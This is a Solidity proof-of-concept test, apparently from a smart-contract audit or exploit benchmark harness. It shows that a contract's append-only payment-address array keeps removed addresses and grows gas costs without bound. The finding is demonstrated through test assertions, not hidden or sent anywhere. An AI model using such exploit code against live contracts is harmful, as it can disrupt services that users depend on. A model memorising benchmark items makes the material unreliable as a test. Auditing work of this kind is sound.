// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9007_L00_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("broken_invariant", 1);

        uint256 n = 500;
        _addManyPaymentAddresses(n);

        address removed = address(uint160(1));
        blueprint.removePaymentAddress(removed);

        // Invariant broken: getPaymentAddresses() must not return disabled/removed
        // payment addresses, yet the append-only array keeps them forever.
        address[] memory addrs = blueprint.getPaymentAddresses();
        assertEq(addrs.length, n, "array never shrinks on removal");
        assertEq(addrs[0], removed, "removed address still enumerated");
        assertFalse(blueprint.paymentAddressEnableMp(removed), "removed address is disabled");

        // Unbounded O(n) copy: gas cost grows linearly with array length.
        uint256 g0 = gasleft();
        blueprint.getPaymentAddresses();
        uint256 used = g0 - gasleft();
        assertGt(used, 150_000, "unbounded O(n) copy");
    }

    function _addManyPaymentAddresses(uint256 count) private {
        for (uint256 i = 0; i < count; i++) {
            blueprint.addPaymentAddress(address(uint160(i + 1)));
        }
    }
}
